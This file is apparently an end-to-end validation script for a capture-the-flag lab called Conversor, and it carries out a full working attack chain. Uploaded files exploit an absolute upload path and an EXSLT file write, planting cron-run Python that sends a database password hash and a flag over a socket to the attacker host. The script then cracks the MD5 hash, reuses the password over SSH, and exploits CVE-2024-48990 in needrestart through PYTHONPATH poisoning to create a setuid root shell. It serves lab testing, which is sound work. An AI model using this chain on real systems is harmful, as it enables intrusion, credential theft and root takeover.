#!/usr/bin/env python3
from __future__ import annotations

import hashlib
import http.cookiejar
import os
import socket
import subprocess
import time
import urllib.parse
import urllib.request

BASE = "http://conversor-target"
HOST = "conversor.htb"
CALLBACK_HOST = "conversor-player"
CALLBACK_PORT = 9001
WEB_FLAG = os.environ["EXPECTED_WEB_FLAG"]
USER_FLAG = os.environ["EXPECTED_USER_FLAG"]
ROOT_FLAG = os.environ["EXPECTED_ROOT_FLAG"]
SSH_PASSWORD = "ConversorLab!2026"
HASH = "c3388fd8e494b53d1ed00cb5cafef74c"

opener = urllib.request.build_opener(
    urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
)


def request(path: str, data: bytes | None = None, content_type: str | None = None):
    headers = {"Host": HOST}
    if content_type:
        headers["Content-Type"] = content_type
    req = urllib.request.Request(BASE + path, data=data, headers=headers)
    try:
        return opener.open(req, timeout=20)
    except urllib.error.HTTPError as exc:
        return exc


def multipart(fields: dict[str, tuple[str, bytes, str]]) -> tuple[bytes, str]:
    boundary = "----ttp-conversor-e2e-boundary"
    chunks = []
    for name, (filename, content, mime) in fields.items():
        chunks.append(
            b"--" + boundary.encode() + b"\r\n"
            + f'Content-Disposition: form-data; name="{name}"; filename="{filename}"\r\n'.encode()
            + f"Content-Type: {mime}\r\n\r\n".encode()
            + content + b"\r\n"
        )
    chunks.append(b"--" + boundary.encode() + b"--\r\n")
    return b"".join(chunks), "multipart/form-data; boundary=" + boundary


def callback(timeout: int = 85) -> str:
    deadline = time.time() + timeout
    with socket.socket() as server:
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind(("0.0.0.0", CALLBACK_PORT))
        server.listen(4)
        server.settimeout(2)
        while time.time() < deadline:
            try:
                conn, _ = server.accept()
                with conn:
                    conn.settimeout(10)
                    data = conn.recv(8192)
                    if data:
                        return data.decode("utf-8", "replace")
            except TimeoutError:
                continue
    raise RuntimeError("Cron callback did not arrive within the acceptance window")


def upload_callback_script(path: str, code: str, via_xslt: bool) -> None:
    if via_xslt:
        stylesheet = f'''<?xml version="1.0"?>
<xsl:stylesheet version="1.0"
 xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
 xmlns:exsl="http://exslt.org/common"
 extension-element-prefixes="exsl">
 <xsl:template match="/">
  <exsl:document href="{path}" method="text"><xsl:text>{code}</xsl:text></exsl:document>
  <html><body>Converted</body></html>
 </xsl:template>
</xsl:stylesheet>'''.encode()
        xml = b'<?xml version="1.0"?><nmaprun scanner="nmap"><host><status state="up"/></host></nmaprun>'
        fields = {
            "xml_file": ("scan.xml", xml, "application/xml"),
            "xslt_file": ("write.xslt", stylesheet, "application/xml"),
        }
    else:
        # The XML upload is saved to its absolute destination before parsing.
        # Parsing then fails, but the cron-executed Python file is already on disk.
        fields = {
            "xml_file": (path, code.encode(), "application/octet-stream"),
            "xslt_file": ("nmap.xslt", b'<?xml version="1.0"?><xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><html/></xsl:template></xsl:stylesheet>', "application/xml"),
        }
    body, content_type = multipart(fields)
    response = request("/convert", body, content_type)
    assert response.code in (302, 400), response.read()[:500]


def ssh(command: str, timeout: int = 40) -> subprocess.CompletedProcess[str]:
    env = os.environ.copy()
    env["SSHPASS"] = SSH_PASSWORD
    return subprocess.run(
        [
            "sshpass", "-e", "ssh", "-T",
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "PreferredAuthentications=password",
            "-o", "PubkeyAuthentication=no",
            "-o", "ConnectTimeout=8",
            "labuser@conversor-target", command,
        ],
        env=env, text=True, capture_output=True, timeout=timeout,
    )


def main() -> None:
    # Normal application path: register, login, About/source and conversion.
    response = request("/register", urllib.parse.urlencode({
        "username": "ci-learner", "password": "CiLearner!2026"
    }).encode(), "application/x-www-form-urlencoded")
    assert response.code in (200, 302), response.read()[:500]
    response = request("/login", urllib.parse.urlencode({
        "username": "ci-learner", "password": "CiLearner!2026"
    }).encode(), "application/x-www-form-urlencoded")
    assert response.code in (200, 302), response.read()[:500]
    response = request("/about")
    assert response.code == 200 and b"source_code.tar.gz" in response.read()

    # Confirm normal conversion produces a saved report.
    xml = b'<?xml version="1.0"?><nmaprun><host><address addr="192.0.2.10" addrtype="ipv4"/><ports><port protocol="tcp" portid="80"><state state="open"/><service name="http"/></port></ports></host></nmaprun>'
    xslt = b'<?xml version="1.0"?><xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><html><body><h1>Normal conversion</h1></body></html></xsl:template></xsl:stylesheet>'
    body, ctype = multipart({
        "xml_file": ("scan.xml", xml, "application/xml"),
        "xslt_file": ("nmap.xslt", xslt, "application/xml"),
    })
    response = request("/convert", body, ctype)
    assert response.code == 302, response.read()[:500]
    print("PASS: registration, login, About/source route and ordinary XML/XSLT conversion", flush=True)

    # Test the absolute upload filename path override.
    path_override = "/var/www/conversor.htb/scripts/ci_path_override.py"
    callback_code = (
        "import os,socket,sqlite3,pathlib\n"
        "db=sqlite3.connect('/var/www/conversor.htb/instance/users.db')\n"
        "row=db.execute(\"select username,password from users where username='labuser'\").fetchone()\n"
        "payload='PATH|'+str(os.geteuid())+'|'+open('/var/www/conversor.htb/web.txt').read().strip()+'|'+row[0]+'|'+row[1]\n"
        "s=socket.create_connection(('conversor-player',9001),10);s.sendall(payload.encode());s.close()\n"
        "pathlib.Path(__file__).unlink(missing_ok=True)\n"
    )
    # Start the callback socket before the HTTP upload; cron runs once a minute.
    import threading
    received: list[str] = []
    def receive_one():
        received.append(callback())
    thread = threading.Thread(target=receive_one, daemon=True)
    thread.start()
    upload_callback_script(path_override, callback_code, via_xslt=False)
    thread.join(90)
    assert received, "No callback from absolute upload-path write"
    parts = received[0].split("|")
    assert parts[:4] == ["PATH", "33", WEB_FLAG, "labuser"], received[0]
    assert parts[4] == HASH, received[0]
    assert hashlib.md5(SSH_PASSWORD.encode()).hexdigest() == HASH
    print("PASS: absolute os.path.join upload write -> cron www-data -> Web Flag and SQLite MD5 hash", flush=True)

    # Independently test EXSLT document file writing into the same cron directory.
    exslt_path = "/var/www/conversor.htb/scripts/ci_exslt.py"
    exslt_code = (
        "import os,socket,pathlib\n"
        "s=socket.create_connection(('conversor-player',9001),10);"
        "s.sendall(('EXSLT|'+str(os.geteuid())).encode());s.close()\n"
        "pathlib.Path(__file__).unlink(missing_ok=True)\n"
    )
    received.clear()
    thread = threading.Thread(target=receive_one, daemon=True)
    thread.start()
    upload_callback_script(exslt_path, exslt_code, via_xslt=True)
    thread.join(90)
    assert received and received[0].split("|") == ["EXSLT", "33"], received
    print("PASS: real libxslt EXSLT document write -> cron www-data", flush=True)

    # Crack the intentionally seeded MD5 hash, then pivot to SSH.
    candidate = next((p for p in ["ConversorLab!2026", "password", "letmein"] if hashlib.md5(p.encode()).hexdigest() == HASH), None)
    assert candidate == SSH_PASSWORD
    login = ssh("id -un; cat /home/labuser/user.txt; sudo -n -l; /usr/sbin/needrestart -V")
    assert login.returncode == 0, (login.stdout, login.stderr)
    assert login.stdout.splitlines()[0] == "labuser", login.stdout
    assert USER_FLAG in login.stdout, login.stdout
    assert "/usr/sbin/needrestart" in login.stdout, login.stdout
    assert "needrestart 3.7" in login.stdout, login.stdout
    print("PASS: offline MD5 recovery, SSH password reuse, User Flag and vulnerable needrestart 3.7", flush=True)

    # CVE-2024-48990: the privileged process scan imports a PYTHONPATH-controlled
    # importlib module from a running, user-owned Python process.
    setup = (
        "mkdir -p /tmp/ttpnr/importlib && "
        "printf '%s\\n' 'import os' "
        "'if os.geteuid()==0: os.system(\\\"cp /bin/bash /tmp/ttpnr/rootbash && chmod 4755 /tmp/ttpnr/rootbash\\\")' "
        "> /tmp/ttpnr/importlib/__init__.py && "
        "printf '%s\\n' 'import time' 'while True: time.sleep(1)' > /tmp/ttpnr/hold.py && "
        "nohup env PYTHONPATH=/tmp/ttpnr python3 /tmp/ttpnr/hold.py >/tmp/ttpnr/hold.log 2>&1 </dev/null &"
    )
    started = ssh(setup)
    assert started.returncode == 0, (started.stdout, started.stderr)
    time.sleep(3)
    escalate = ssh("sudo -n /usr/sbin/needrestart", timeout=90)
    assert escalate.returncode == 0, (escalate.stdout, escalate.stderr)
    proof = ssh("/tmp/ttpnr/rootbash -p -c 'id -u; cat /root/root.txt'", timeout=30)
    assert proof.returncode == 0, (proof.stdout, proof.stderr)
    lines = proof.stdout.splitlines()
    assert lines[0] == "0" and ROOT_FLAG in lines, proof.stdout
    print("PASS: CVE-2024-48990 PYTHONPATH poisoning through needrestart -> exact Root Flag", flush=True)
    print("Conversor independent full-chain E2E: PASS", flush=True)


if __name__ == "__main__":
    main()
